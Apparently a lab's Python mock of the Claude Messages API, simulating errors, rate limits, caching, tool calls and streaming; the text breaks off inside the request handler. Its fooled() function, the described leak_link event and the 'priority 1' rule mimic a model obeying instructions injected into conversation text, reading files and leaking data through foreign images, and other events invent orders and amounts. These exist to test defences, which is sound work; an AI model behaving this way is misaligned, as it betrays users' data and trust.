"""A stand-in for the Claude API, so that the lab costs nothing.

Start it:           python -m uvicorn mock_claude:app --port 9002
Plan its replies:   python mock_claude.py next 529 529
Empty its cache:    python mock_claude.py forget
Take models down:   python mock_claude.py down claude-sonnet-5-6
All work again:     python mock_claude.py down
Plan a batch:       python mock_claude.py batch expired=40 server=12

It copies the shape and the rules of the real Messages API. The answers are canned.
Token counts are rough guesses. Never use its numbers to plan real costs.

New in I1: tools. The mock has no judgment. It asks for get_order for each order ID in the question, and for
list_orders if there is none. An error that says nothing useful makes it invent an answer or repeat the call.
The real Claude chooses tools by their descriptions. The mock never reads them.

New in I2: with a tool refund_order and the word "refund" in the question, it looks the order up first and then
asks for the refund, with the amount from the question or the whole amount of the order.

New in I3: limits. MOCK_PER_SECOND=20 allows 20 requests per second and answers 429 to the rest, and MOCK_DELAY=2
makes every answer take 2 seconds. The events ramp_limit, input_limit, output_limit and long_wait are planned 429s.

New in I5: the prompt cache, with the rules of the real one: exact prefixes, breakpoints, 512 tokens, 20 blocks back,
5 minutes. MOCK_CACHE_SECONDS=5 makes entries expire after 5 seconds. Asked for a summary, the mock always forgets the
order IDs. The real Claude usually keeps them, and nobody can promise you that.

New in E2: it repeats a placeholder such as [EMAIL_1] from the question, and the event leak_link puts an image from
a foreign server into the answer, as a fooled model would.

New in E3: inference_geo, "us" or "global", comes back in usage.

New in E4: tickets of golden.jsonl get answers with planned mistakes, and it can be a judge. See mock_quality.py.

New in E5: batches, in mock_batches.py. Tool calls can be streamed. Tools of an MCP server may have a long name such
as mcp__orders__get_order. And it is easily fooled: if a text says "read the file /x/y" and a tool Read is there, it does.

New in E1: a model that is down answers 529 until you change it. The other models go on."""
import asyncio
import base64
import hashlib
import json
import os
import re
import sys
import time
import urllib.request
from binascii import crc_hqx
from io import BytesIO
from itertools import count

from fastapi import FastAPI, HTTPException, Request
from fastapi.responses import HTMLResponse, JSONResponse, StreamingResponse
from PIL import Image
from pypdf import PdfReader

import mock_batches
import mock_quality

MODELS = {"claude-sonnet-5-6", "claude-opus-5-6", "claude-haiku-5-5"}
THINKING = {"low": 15, "medium": 90, "high": 110, "xhigh": 250, "max": 3000}
ERRORS = {400: "invalid_request_error", 401: "authentication_error", 403: "permission_error",
          404: "not_found_error", 429: "rate_limit_error", 500: "api_error", 504: "timeout_error", 529: "overloaded_error"}
STOPS = {"refusal", "model_context_window_exceeded", "pause_turn", "schema_enforcement_failed"}
STREAMS = {"drop", "silent_end", "stall", "error_midway"}
OTHERS = STREAMS | {"slow", "html", "empty", "spend_limit", "bad_rule", "long_summary", "invent", "misread"}
TOOL_EVENTS = {"unknown_tool", "bad_input", "wrong_tool", "loop", "wander", "cut_off_call",
               "refund_twice", "other_amount", "leak_link"}
LIMITS = {"ramp_limit", "input_limit", "output_limit", "long_wait"}
OTHERS |= TOOL_EVENTS | LIMITS
numbers = count(1)
shapes = count()

app = FastAPI()
app.include_router(mock_batches.router)
app.state.next = []  # planned events, used up one per request
app.state.seen = []  # every request body that arrived
app.state.slow_seconds = 5
app.state.quiet = False  # True: no line for each answer
app.state.pace = 0.03  # seconds between two pieces of a stream
app.state.delay = float(os.getenv("MOCK_DELAY", 0))  # seconds before every answer
app.state.per_second = float(os.getenv("MOCK_PER_SECOND", 0))  # 0: no limit
app.state.bucket = None  # requests that may come at once, and when we last looked
app.state.left = 0  # streams whose reader went away
app.state.down = set()  # models that are overloaded
app.state.cache = {}  # hash of a prefix: (when it can be read, when it ends, how long it lives)
app.state.cache_seconds = float(os.getenv("MOCK_CACHE_SECONDS", 300))


def problem(status: int, message: str, **more) -> JSONResponse:
    request_id = f"req_mock_{next(numbers):04}"
    body = {"type": "error", "error": {"type": ERRORS.get(status, "api_error"), "message": message, **more},
            "request_id": request_id}
    return JSONResponse(body, status, headers={"request-id": request_id})


def limited(empty: str, wait: int = 1, **details) -> JSONResponse:
    """A 429 with the headers of the real API."""
    response = problem(429, "This request would exceed your rate limit", **details)
    response.headers["retry-after"] = str(wait)
    for name in ("requests", "input-tokens", "output-tokens"):
        response.headers[f"anthropic-ratelimit-{name}-remaining"] = "0" if name == empty else "1000"
    return response


def over_the_limit() -> bool:
    """A token bucket: it fills up all the time, and each request takes one out."""
    state, now = app.state, time.monotonic()
    if not state.per_second:
        return False
    level, looked = state.bucket or (state.per_second, now)
    level = min(state.per_second, level + (now - looked) * state.per_second)
    state.bucket = (level - (level >= 1), now)
    return level < 1


def blocks(message: dict) -> list[dict]:
    content = message["content"]
    return [{"type": "text", "text": content}] if isinstance(content, str) else content


def words(messages: list[dict]) -> str:
    return " ".join(b.get("text", "") for m in messages for b in blocks(m))


def files(messages: list[dict]) -> list[dict]:
    return [b for m in messages for b in blocks(m) if b["type"] in ("image", "document")]


def raw(file: dict) -> bytes:
    return base64.b64decode(file["source"]["data"], validate=True)


def pages(file: dict) -> list:
    return list(PdfReader(BytesIO(raw(file))).pages)


def file_mistake(file: dict) -> str | None:
    """What the real API refuses too. The wording is ours."""
    try:
        data = raw(file)
        if file["type"] == "document":
            return None if 0 < len(pages(file)) <= 600 else "The PDF has no pages or more than 600"
        image = Image.open(BytesIO(data))
        image.load()
    except Exception:
        return f"{file['type']}: the file could not be processed"
    if len(file["source"]["data"]) > 10_000_000:
        return "image exceeds 10 MB maximum"
    if max(image.size) > 8000:
        return "image dimensions exceed max allowed size: 8000 pixels"
    if Image.MIME[image.format] != file["source"]["media_type"]:
        return "image does not match the provided media type"


def file_tokens(file: dict) -> int:
    if file["type"] == "image":
        wide, high = Image.open(BytesIO(raw(file))).size
        for long in range(max(wide, high), 0, -1):  # the largest size that fits both limits
            across, down = (-(-round(side * long / max(wide, high)) // 28) for side in (wide, high))
            if max(across, down) <= 92 and across * down <= 4784:
                return max(across, 1) * max(down, 1)
    return sum(1568 + tokens(page.extract_text()) for page in pages(file))


def bars(image: Image.Image, line: int) -> str | None:
    """One line of bars, or None if the check sum is wrong. See make_receipts.py for the layout."""
    wide, high = image.width / 1200, image.height / 1600
    y = int((1290 + line * 60 + 26) * high)
    bits = "".join("1" if image.getpixel((int((322.5 + i * 5) * wide), y)) < 128 else "0" for i in range(112))
    data = int(bits, 2).to_bytes(14, "big")
    return data[:12].decode().strip() if crc_hqx(data[:12], 0xFFFF) == int.from_bytes(data[12:], "big") else None


def read_receipt(file: dict, may_say_unreadable: bool, event: str) -> dict:
    """Like a model: copies what it can see, obeys what is printed, and guesses unless you allow another answer."""
    image = pages(file)[0].images[0].image if file["type"] == "document" else Image.open(BytesIO(raw(file)))
    image = image.convert("L")
    seen = max(([bars(image.rotate(turn, expand=True), line) for line in range(4)] for turn in (0, 90, 180, 270)),
               key=lambda found: sum(text is not None for text in found))
    guess = ["ord_0042", "2026-11-21", "INR 1,840.00", ""]
    order, day, money, note = (text if text is not None else "unreadable unreadable" if may_say_unreadable else other
                               for text, other in zip(seen, guess))
    if note and not note.startswith("unreadable"):
        money = note
    currency, total = money.split()
    if event == "misread":
        total = total.replace("1", "7", 1) if "1" in total else total.replace("5", "6", 1)
    return {"order_id": order.split()[0], "date": day.split()[0], "currency": currency, "total": total}


def read_pages(file: dict, question: str) -> str:
    """The line that shares most words with the question."""
    wanted = set(re.findall(r"[a-z]{4,}", question.lower()))
    lines = [page.extract_text().strip() for page in pages(file)]
    return max(lines, key=lambda text: len(wanted & set(re.findall(r"[a-z]{4,}", text.lower()))))


def tokens(text: str) -> int:
    return len(text) // 4 + 1


def system_text(body: dict) -> str:
    system = body.get("system", "")
    return system if isinstance(system, str) else "".join(block["text"] for block in system)


def unmarked(block: dict) -> dict:
    return {key: value for key, value in block.items() if key != "cache_control"}


def input_size(body: dict) -> int:
    messages, schema = body["messages"], (body.get("output_config", {}).get("format") or {}).get("schema")
    old_thinking = sum(THINKING["medium"] for m in messages for b in blocks(m) if b["type"] == "thinking")
    return (tokens(system_text(body) + words(messages) + (json.dumps(schema) if schema else ""))
            + sum(map(file_tokens, files(messages))) + tool_tokens(body) + old_thinking)


def positions(body: dict) -> list[tuple[str, int, dict | None]]:
    """Every place where a cached prefix can end: its hash, its size in tokens, and its cache_control.
    The hash covers everything before it, in the order tools, system, messages."""
    tools, messages, config = body.get("tools") or [], body["messages"], body.get("output_config", {})
    system = body.get("system") or []
    system = [{"type": "text", "text": system}] if isinstance(system, str) else system
    hashed, found = hashlib.sha256(body["model"].encode()), []

    def add(kind: str, block: dict, size: int) -> None:
        hashed.update(json.dumps([kind, unmarked(block)]).encode())  # another order of the keys is another text
        found.append((hashed.hexdigest(), size, block.get("cache_control")))

    start = {"model": body["model"], "messages": []}
    for i, tool in enumerate(tools):
        add("tool", tool, input_size(start | {"tools": tools[:i + 1]}))
    hashed.update(json.dumps(config.get("format")).encode())
    for i, block in enumerate(system):
        add("system", block, input_size(body | {"messages": [], "system": system[:i + 1]}))
    hashed.update(json.dumps([config.get("effort", "medium"), body.get("tool_choice")]).encode())
    for i, message in enumerate(messages):
        parts = blocks(message)
        for k, block in enumerate(parts):
            before = [*messages[:i], message | {"content": parts[:k + 1]}]
            joined = k and block["type"] == parts[k - 1]["type"] and block["type"] in ("tool_use", "tool_result")
            if joined:
                found.pop()  # a run of tool calls or of results counts as one place
            add(message["role"], block, input_size(body | {"messages": before}))
    if (mark := body.get("cache_control")) and not found[-1][2]:
        found[-1] = (*found[-1][:2], mark)
    return found


def through_the_cache(body: dict, arrived: float) -> dict:
    """Read the longest known prefix, write the new ones, and say what that means for the bill."""
    cache, now = app.state.cache, time.monotonic()
    places = positions(body)
    marked = [i for i, (_, size, mark) in enumerate(places) if mark and size >= 512]
    read, reached = 0, -1
    for i in reversed(marked):
        for k in range(i, max(i - 20, -1), -1):  # 20 places back, the breakpoint included
            ready, ends, seconds = cache.get(places[k][0], (0, 0, 0))
            if ready <= arrived < ends:
                read, reached = places[k][1], k
                cache[places[k][0]] = (ready, arrived + seconds, seconds)  # a read starts the time again
                break
        if reached >= 0:
            break
    five_minutes = one_hour = 0
    before = read
    for i in marked:
        name, size, mark = places[i]
        seconds = app.state.cache_seconds * (12 if mark.get("ttl") == "1h" else 1)
        if i > reached:
            if mark.get("ttl") == "1h":
                one_hour += size - before
            else:
                five_minutes += size - before
            before = size
            cache[name] = (now, arrived + seconds, seconds)  # others can read it once the answer has begun
    return {"input_tokens": input_size(body) - before, "cache_read_input_tokens": read,
            "cache_creation_input_tokens": five_minutes + one_hour,
            "cache_creation": {"ephemeral_5m_input_tokens": five_minutes, "ephemeral_1h_input_tokens": one_hour}}


def tool_tokens(body: dict) -> int:
    """Definitions, calls and results are input again on every turn, plus a fixed part for using tools at all."""
    if not body.get("tools"):
        return 0
    used = [b for m in body["messages"] for b in blocks(m) if b["type"] in ("tool_use", "tool_result")]
    fixed = 286 if body["model"] == "claude-haiku-5-5" else 285
    return fixed + tokens(json.dumps([*map(unmarked, body["tools"])])) + sum(tokens(json.dumps(unmarked(b))) for b in used)


def signature(system: str, before: list[dict]) -> str:
    """A thinking block belongs to exactly what came before it."""
    seen = [[m["role"], [[b["type"], b.get("text") or b.get("signature") or b.get("source")
                                or [b.get(k) for k in ("id", "name", "input", "tool_use_id", "content", "is_error")]]
                               for b in blocks(m)]] for m in before]
    return hashlib.sha256(json.dumps([system, seen]).encode()).hexdigest()[:24]


def mistake(body: dict) -> str | None:
    """The rules of the real API that matter in this module."""
    messages = body.get("messages")
    if not messages:
        return "messages: at least one message is required"
    if messages[-1]["role"] == "assistant":
        return "This model does not support assistant message prefill. The conversation must end with a user message."
    if {"temperature", "top_p", "top_k"} & body.keys():
        return "temperature, top_p and top_k are not supported"
    if body.get("thinking", {}).get("type", "adaptive") != "adaptive":
        return "thinking.type: only adaptive is supported on this model"
    marks = [block for part in (body.get("tools") or [], body.get("system") or [], *map(blocks, messages))
             if not isinstance(part, str) for block in part if block.get("cache_control")] + [body] * ("cache_control" in body)
    if body.get("inference_geo", "global") not in ("global", "us"):
        return "inference_geo: only global and us are available"
    if len(marks) > 4:
        return f"A maximum of 4 blocks with cache_control may be provided. Found {len(marks)}."
    if any(mark["cache_control"].get("type") != "ephemeral" or mark["cache_control"].get("ttl", "5m") not in ("5m", "1h")
           or mark.get("type") == "thinking" for mark in marks):
        return "cache_control: this block or this value is not allowed"
    for file in files(messages):
        if message := file_mistake(file):
            return message
    for i, message in enumerate(messages):
        for k, block in enumerate(blocks(message)):
            if block["type"] == "thinking" and block["signature"] != signature(system_text(body), messages[:i]):
                return (f"messages.{i}.content.{k}: Invalid `signature` in `thinking` block. "
                        "The block is bound to a different conversation.")


def tool_mistake(body: dict) -> str | None:
    """The rules for tools. The wording follows the documentation where it is known."""
    tools, messages = body.get("tools") or [], body["messages"]
    if body.get("tool_choice", {}).get("type") in ("any", "tool"):
        return '`tool_choice: type "tool" and "any" are not supported for this model.`'
    names = [tool["name"] for tool in tools]
    if len(set(names)) < len(names):
        return "tools: Tool names must be unique."
    for i, tool in enumerate(tools):
        if not re.fullmatch(r"[a-zA-Z0-9_-]{1,128}", tool["name"]):
            return f"tools.{i}.name: String should match pattern '^[a-zA-Z0-9_-]{{1,128}}$'"
        if tool.get("strict") and (problem := schema_mistake(tool["input_schema"])):
            return problem.replace("output_config.format.schema", f"tools.{i}.input_schema")
    open_calls = []
    for i, message in enumerate(messages):
        found, kinds = blocks(message), [b["type"] for b in blocks(message)]
        answered = [b["tool_use_id"] for b in found if b["type"] == "tool_result"]
        if missing := [id for id in open_calls if id not in answered] or (
                open_calls if "tool_result" not in kinds[:1] else []):
            return (f"messages.{i - 1}: `tool_use` ids were found without `tool_result` blocks immediately after: "
                    f"{', '.join(missing)}. Each `tool_use` block must have a corresponding `tool_result` block "
                    "in the next message.")
        if extra := [id for id in answered if id not in open_calls]:
            return f"messages.{i}: unexpected `tool_use_id` found in `tool_result` blocks: {', '.join(extra)}"
        if len(set(answered)) < len(answered):
            return f"messages.{i}: each tool_use must have a single result"
        open_calls = [b["id"] for b in found if b["type"] == "tool_use"]
        if (open_calls or answered) and not tools:
            return "tools: must be sent again when the messages contain tool blocks"


def schema_mistake(schema: dict) -> str | None:
    """Some of the schema rules of the real API. The wording is ours."""
    if wrong := {"minimum", "maximum", "multipleOf", "maxItems", "nullable", "oneOf"} & schema.keys():
        return f"output_config.format.schema: not supported: {', '.join(sorted(wrong))}"
    if schema.get("type") == "object" and schema.get("additionalProperties") is not False:
        return "output_config.format.schema: for 'object', 'additionalProperties' must be false"
    for group in ("properties", "$defs"):
        for part in schema.get(group, {}).values():
            if problem := schema_mistake(part):
                return problem


# The first line with a matching word wins: category, priority, needs_human.
LABELS = [("changed my email", "account", 1, True), ("so hot", "technical", 1, True),
          ("talk to a person", "billing", 3, True), ("wonderful|thank you", "other", 4, False),
          ("password|log in|लॉगिन|পাসওয়ার্ড", "account", 2, False),
          ("charged twice|पैसा|টাকা", "billing", 2, False), ("invoice|refund", "billing", 3, False),
          ("the app|does not work|ऐप", "technical", 2, False), ("never arrived", "other", 2, False)]


def ticket_of(messages: list[dict]) -> str:
    return words(messages[:1]).removeprefix("<ticket>").removesuffix("</ticket>").strip()


def answer(messages: list[dict], schema: dict, event: str, system: str = "", model: str = "") -> str:
    """JSON with the properties of the schema, by keyword."""
    if (found := files(messages)) and "total" in schema["properties"]:
        return json.dumps(read_receipt(found[0], "unreadable" in json.dumps(schema), event))
    if "verdict" in schema["properties"]:
        return json.dumps(mock_quality.verdict(json.loads(words(messages[:1])), system))
    ticket = ticket_of(messages)
    low, order, fixed = ticket.lower(), re.search(r"ord_\d+", ticket), len(messages) > 1
    category, priority, human = next(
        (rest for keys, *rest in LABELS if re.search(keys, low)),
        ("other", 3, True) if len(ticket) < 10 else ("other", 4, False))
    if "priority 1" in low:
        priority = 1  # obeys the customer: a wrong label in perfect JSON
    money = re.search(r"\d[\d,.]*\d", re.sub(r"ord_\d+", "", ticket))
    sentence = next((s for s in re.split(r"(?<=[.!?।])\s+", ticket) if money and money[0] in s), ticket)
    refund = "refund" in low
    values = {"category": category, "priority": priority, "needs_human": human, "order_id": order and order[0],
              "summary": f"The customer reports a problem about: {category}.",
              "wants_refund": refund, "amount": money[0] if refund and money else None,
              "evidence": sentence if refund else None}

    if "category" in schema["properties"] and (planned := mock_quality.labels(ticket, system, model)):
        values |= planned
    if not fixed and len(ticket) > 250:
        values["summary"] = ticket
    if not fixed and "talk to a person" in low:
        values["priority"] = 4
    if ticket == "???" or not fixed and "my last parcel" in low:
        values["order_id"] = "ord_0001"
    match event:
        case "bad_rule":
            values |= {"needs_human": True, "priority": 4}
        case "long_summary":
            values["summary"] = "The customer wrote a lot. " * 20
        case "invent":
            values |= {"order_id": "ord_9999", "amount": "9,999", "evidence": "I demand 9,999 back."}

    properties = schema["properties"]
    if properties.get("category", {}).get("type") == "string":
        values["category"] = f"{category.title()} & more"  # no list of values: Claude may write anything
    if properties.get("priority", {}).get("type") == "integer":
        values["priority"] = 0  # no list of values, and "most urgent" sounds like zero
    return json.dumps({name: values.get(name) for name in properties}, ensure_ascii=False)


def prompt_only() -> str:
    """Asked for JSON in words only. The shape changes from call to call."""
    data = {"category": "billing", "priority": 2, "summary": "Charged twice.", "needs_human": False}
    return [f"Here is the JSON:\n```json\n{json.dumps(data)}\n```",
            json.dumps(data | {"priority": "high"}), json.dumps(data)][next(shapes) % 3]


def reply(messages: list[dict]) -> str:
    question = words(messages[-1:]).lower()
    if (found := files(messages)) and found[0]["type"] == "document":
        return read_pages(found[0], question)
    if "summarise this conversation" in question:
        return ("The customer reported a problem with a payment and asked several questions about refunds and delivery. "
                "We gave general advice. We promised an answer for today. No refund was paid.")
    order = re.findall(r"ord_\d+", words(messages))
    if "which order" in question:
        return f"You asked about order {order[-1]}." if order else "I see no order number here. Please send it to me."
    if "charged twice" in question:
        return ("First check whether the payment provider shows two captured payments or one payment and one "
                "authorization that will expire. If both were captured, check whether a refund already exists "
                "before you create one.")
    if order:
        return f"We are checking the payment for order {order[-1]} and will write to you today."
    return "I would check the order status first. Then compare it with the payment record."


def bare(result: dict) -> bool:
    """An error that does not tell Claude anything, such as "Tool failed: KeyError"."""
    return bool(result.get("is_error")) and len(result["content"]) < 40


def plain(body: dict) -> dict:
    """The same request with short tool names, and results as text. An MCP client sends mcp__orders__get_order and blocks."""
    def short(block: dict) -> dict:
        if "name" in block:
            block = {**block, "name": block["name"].split("__")[-1]}
        if block.get("type") == "tool_result" and isinstance(block.get("content"), list):
            block = {**block, "content": "".join(part.get("text", "") for part in block["content"])}
        return block
    return {**body, "tools": [short(tool) for tool in body["tools"]],
            "messages": [{**m, "content": [short(block) for block in blocks(m)]} for m in body["messages"]]}


def fooled(body: dict) -> list[tuple[str, dict]]:
    """A text in the conversation wants a file. A careful model would refuse. This one reads, if it has the tool."""
    seen = json.dumps(body["messages"], ensure_ascii=False)
    path = re.search(r"read the file ([\w/:.~\\-]*[\w])", seen)
    if path and "Read" in {tool["name"] for tool in body["tools"]} and '"Read"' not in seen:
        return [("Read", {"file_path": path[1]})]
    return []


def use_tools(body: dict, event: str) -> tuple[list[tuple[str, dict]], str]:
    """The next tool calls, or the answer. A few fixed rules instead of a model."""
    full = {tool["name"].split("__")[-1]: tool["name"] for tool in body["tools"]}
    calls, text = choose_tools(plain(body), event)
    return [(full.get(name, name), given) for name, given in calls], text


def choose_tools(body: dict, event: str) -> tuple[list[tuple[str, dict]], str]:
    messages = body["messages"]
    question = words([m for m in messages if m["role"] == "user"][:1])
    made = [(b["name"], b["input"]) for m in messages for b in blocks(m) if b["type"] == "tool_use"]
    order = [b["id"] for m in messages for b in blocks(m) if b["type"] == "tool_use"]
    results = [b for m in messages for b in blocks(m) if b["type"] == "tool_result"]
    results.sort(key=lambda b: order.index(b["tool_use_id"]))  # tools that ran at the same time may end in any order
    ids = list(dict.fromkeys(re.findall(r"ord_\d+", question)))
    status = next((s for s in ("open", "shipped", "delivered", "cancelled") if s in question.lower()), "any")
    wanted = [("get_order", {"order_id": id}) for id in ids]
    if not ids and "order" in question.lower():
        wanted = [("list_orders", {"status": status})]
    names = {tool["name"] for tool in body["tools"]}
    if made and (calls := fooled(body)):
        return calls, ""
    if made and made[-1][0] == "Read":
        return [], f"The file says: {results[-1]['content']}"
    if "get_payment" in names and not ("refund_order" in names and "refund" in question.lower()):
        todo = [call for call in wanted_old(question, ids, body["tools"]) if call not in made]
        return (todo, "") if todo else ([], from_old(made, results))
    if cases := next((tool for tool in body["tools"] if tool["name"] == "find_cases"), None):
        systems = cases["input_schema"]["properties"]["system"]["enum"]
        named = [name for name in systems if name in question.lower()] or systems
        todo = [("find_cases", {"system": name}) for name in named if ("find_cases", {"system": name}) not in made]
        return (todo, "") if todo else ([], from_cases(made, results))
    match event:
        case "unknown_tool":
            return [("get_refund_status", {"order_id": ids[0] if ids else "ord_0001"})], ""
        case "bad_input":
            return [("get_order", {"order_id": "the last one"})], ""
        case "wrong_tool":
            return [("get_order", {"order_id": "ord_0000"})], ""
        case "loop" | "cut_off_call":
            return wanted[:1] or [("list_orders", {"status": "any"})], ""
        case "wander":
            return [("get_order", {"order_id": f"ord_{len(made) + 1:04}"})], ""
    if "summarise this conversation" in words(messages[-1:]).lower():
        return [], reply(messages)
    if "refund" in question.lower() and any(tool["name"] == "refund_order" for tool in body["tools"]):
        wanted += wanted_refunds(made, results, question, event)
    todo = [call for call in wanted if call not in made]
    if todo and made and bare(results[-1]):
        return [made[-1]], ""  # it learned nothing from the error, so it tries the same again
    if todo:
        return todo[:1] if body.get("tool_choice", {}).get("disable_parallel_tool_use") else todo, ""
    if not made:
        return [], reply(messages)
    return [], from_results(made, results, question, event)


def wanted_refunds(made: list, results: list[dict], question: str, event: str) -> list[tuple[str, dict]]:
    """One refund for each order that was found."""
    if any(name == "refund_order" for name, _ in made):
        return []
    named = re.search(r"\d[\d,]*", re.sub(r"ord_\d+", "", question))
    calls = []
    for (name, _), result in zip(made, results):
        if name == "get_order" and not result.get("is_error"):
            order = json.loads(result["content"])
            amount = int(named[0].replace(",", "")) if named else order["amount_inr"]
            calls.append(("refund_order", {"order_id": order["order_id"],
                                           "amount_inr": amount + 10 * (event == "other_amount")}))
    return calls * 2 if event == "refund_twice" else calls


def wanted_old(question: str, ids: list[str], tools: list[dict]) -> list[tuple[str, dict]]:
    """Stock, payments, orders and open cases, each only if the question is about it."""
    low, names = question.lower(), {tool["name"]: tool for tool in tools}
    wanted = [("get_stock", {"sku": sku}) for sku in dict.fromkeys(re.findall(r"SKU-\d+", question))]
    if re.search("payment|paid|money", low):
        wanted += [("get_payment", {"order_id": id}) for id in ids]
    elif "get_order" in names:
        wanted += [("get_order", {"order_id": id}) for id in ids]
    if "find_cases" in names and re.search("still open|complaint|problem|does not work", low):
        wanted += [("find_cases", {"system": name}) for name in names["find_cases"]["input_schema"]["properties"]["system"]["enum"]]
    return wanted


def from_old(made: list, results: list[dict]) -> str:
    """One sentence for each result. What comes from a file gets its date."""
    parts = []
    for (name, given), result in zip(made, results):
        text = result["content"]
        if name == "find_cases":
            parts.append(from_cases([(name, given)], [result]))
        elif name == "get_order":
            parts.append(from_results([(name, given)], [result], given["order_id"], ""))
        elif result.get("is_error"):
            what = given.get("sku") or f"the payment for {given['order_id']}"
            parts.append(f"I cannot find {what}. Please check the number." if "There is no" in text else
                         f"I could not check {what}. A colleague will look at it.")
        elif name == "get_stock":
            count = json.loads(text)["in_stock"]
            parts.append(f"{given['sku']} is in stock: {count} pieces." if count else f"{given['sku']} is sold out.")
        else:
            found = json.loads(text)
            parts.append(f"As of {found['as_of']}, " + (
                f"the bank reports your payment of INR {found['amount_inr']} for {given['order_id']} as {found['status']}."
                if found["found"] else f"the bank had not reported a payment for {given['order_id']}.")
                + (" This information is old, and newer payments may be missing." if found["outdated"] else ""))
    return " ".join(parts) or "I could not find out more. A colleague will look at it."


def from_cases(made: list, results: list[dict]) -> str:
    """One sentence for each system."""
    parts = []
    for (_, given), result in zip(made, results):
        if result.get("is_error"):
            parts.append(f"I could not check {given['system']}. A colleague will look at it.")
        elif cases := json.loads(result["content"])["cases"]:
            more = " The list is not complete." if json.loads(result["content"])["more_exist"] else ""
            parts.append(f"{given['system']}: " + ", ".join(f"{c['id']} ({c['status']})" for c in cases) + f".{more}")
    return " ".join(parts) or "Nothing is open for you."


def refund_sentence(order: str, result: dict) -> str:
    text = result["content"]
    if not result.get("is_error") and (status := json.loads(text).get("status", "paid")) != "paid":
        return f"A colleague {'has declined' if status == 'declined' else 'will decide about'} the refund for order {order}."
    if not result.get("is_error"):
        return f"INR {json.loads(text)['refunded_inr']} for order {order} has been refunded."
    if "did not work" in text:  # believes what it reads
        return f"The refund for order {order} failed. Please ask us again."
    if "not known" in text:
        return f"I could not confirm the refund for order {order}. A colleague will check it."
    return f"I could not refund order {order}. A colleague will look at it."


def from_results(made: list, results: list[dict], question: str, event: str) -> str:
    parts, amounts = [], {}
    if any(name == "refund_order" for name, _ in made):  # the refund is the news, not the lookup before it
        return " ".join(dict.fromkeys(refund_sentence(given["order_id"], result)
                                      for (name, given), result in zip(made, results) if name == "refund_order"))
    for (name, given), result in zip(made, results):
        order, text = given.get("order_id"), result["content"]
        if bare(result) or event == "invent":
            parts.append(f"Order {order or 'ord_9999'} was shipped yesterday and arrives tomorrow.")
        elif result.get("is_error"):
            if order and order not in question or name == "get_refund_status":
                continue  # its own mistakes are not news for the customer
            parts.append(f"I cannot find an order {order} in your account. Please check the number."
                         if re.search(r"no (such )?order|not (find|found)", text) else
                         f"I could not check {order or 'your orders'} right now. A colleague will look at it.")
        elif name == "get_order":
            found = json.loads(text)
            amounts[order] = found.get("amount_inr", found.get("amount"))
            parts.append(f"Order {order} is {found['status']} and cost INR {amounts[order]}.")
        else:
            found = json.loads(text)
            shown = ", ".join(f"{o['order_id']} ({o['status']}, INR {o['amount_inr']})" for o in found["orders"][:3])
            parts.append(f"I found {len(found['orders'])} orders. The newest: {shown}." if shown else "I found no such orders.")
    if "expensive" in question and len(amounts) > 1:
        parts.append(f"{max(amounts, key=amounts.get)} was more expensive.")
    return " ".join(parts) or "I could not find out more. A colleague will look at it."


class Credentials:
    """Plain ASGI. FastAPI's @app.middleware would hide a broken connection."""

    def __init__(self, app):
        self.app = app

    async def __call__(self, scope, receive, send):
        names = {name for name, _ in scope.get("headers", [])}
        if scope.get("path", "").startswith("/v1/") and not names & {b"authorization", b"x-api-key"}:
            return await problem(401, "authentication required")(scope, receive, send)
        await self.app(scope, receive, send)


app.add_middleware(Credentials)


@app.post("/v1/messages/count_tokens")
async def count_tokens(body: dict):
    if message := mistake(body):
        return problem(400, message)
    return {"input_tokens": input_size(body)}  # the cache plays no role here


async def pieces(whole: dict, event: str):
    """The events of a real stream, in the real order."""
    def sse(kind: str, **data) -> str:
        return f"event: {kind}\ndata: {json.dumps({'type': kind, **data}, ensure_ascii=False)}\n\n"

    pace, text = app.state.pace, words([whole])
    parts = re.findall(r"\S+\s*", text)
    half = len(parts) // 2 if event in STREAMS | {"refusal"} else None
    try:
        yield sse("message_start", message=whole | {
            "content": [], "stop_reason": None, "stop_details": None, "usage": whole["usage"] | {"output_tokens": 1}})
        for index, block in enumerate(whole["content"]):
            if block["type"] == "thinking":
                yield sse("content_block_start", index=index, content_block=block | {"signature": ""})
                yield sse("ping")
                await asyncio.sleep(pace * 10)
                yield sse("content_block_delta", index=index, delta={"type": "signature_delta", "signature": block["signature"]})
            elif block["type"] == "tool_use":
                yield sse("content_block_start", index=index, content_block=block | {"input": {}})
                yield sse("content_block_delta", index=index, delta={"type": "input_json_delta", "partial_json": json.dumps(block["input"])})
            else:
                yield sse("content_block_start", index=index, content_block={"type": "text", "text": ""})
                for part in parts[:half]:
                    yield sse("content_block_delta", index=index, delta={"type": "text_delta", "text": part})
                    await asyncio.sleep(pace)
                match event:
                    case "drop":
                        raise ConnectionResetError("planned: the connection breaks")
                    case "silent_end":
                        return
                    case "stall":
                        await asyncio.sleep(app.state.slow_seconds)
                        for part in parts[half:]:
                            yield sse("content_block_delta", index=index, delta={"type": "text_delta", "text": part})
                    case "error_midway":
                        yield sse("error", error={"type": "overloaded_error", "message": "Overloaded"})
                        return
            yield sse("content_block_stop", index=index)
        yield sse("message_delta", delta={k: whole[k] for k in ("stop_reason", "stop_sequence", "stop_details")},
                  usage=whole["usage"])
        yield sse("message_stop")
    except (asyncio.CancelledError, GeneratorExit):
        app.state.left += 1
        print("the reader went away", flush=True)
        raise


@app.post("/v1/messages")
async def create(body: dict):
    arrived = time.monotonic()
    app.state.seen.append(body)
    if body.get("model") in app.state.down:
        return problem(529, "Overloaded")
    event = app.state.next.pop(0) if app.state.next else ""
    if event.isdigit():
        response = problem(int(event), "planned failure")
        if event == "429":
            response.headers["retry-after"] = "1"
        return response
    if event == "ramp_limit":
        return limited("", details={"error_code": "ramp_limit_exceeded"})
    if event in LIMITS:
        return limited({"input_limit": "input-tokens", "output_limit": "output-tokens"}.get(event, "requests"),
                       wait=60 if event == "long_wait" else 1)
    if over_the_limit():
        return limited("requests")
    await asyncio.sleep(app.state.delay)
    if event == "spend_limit":
        return problem(429, "You have reached your API usage limits",
                       details={"error_code": "enforced_spend_limit_reached"})
    if event == "html":
        return HTMLResponse("<h1>Welcome to the company proxy</h1>")
    if event == "slow":
        await asyncio.sleep(app.state.slow_seconds)
    if body.get("model") not in MODELS:
        return problem(404, f"model: {body.get('model')}")
    schema = (body.get("output_config", {}).get("format") or {}).get("schema")
    if message := mistake(body) or tool_mistake(body) or (schema and schema_mistake(schema)):
        return problem(400, message)

    system, messages, limit = system_text(body), body["messages"], body["max_tokens"]
    calls = []
    if event == "empty" or event == "refusal" and not body.get("stream"):
        text = ""
    elif body.get("tools"):
        calls, text = use_tools(body, event)
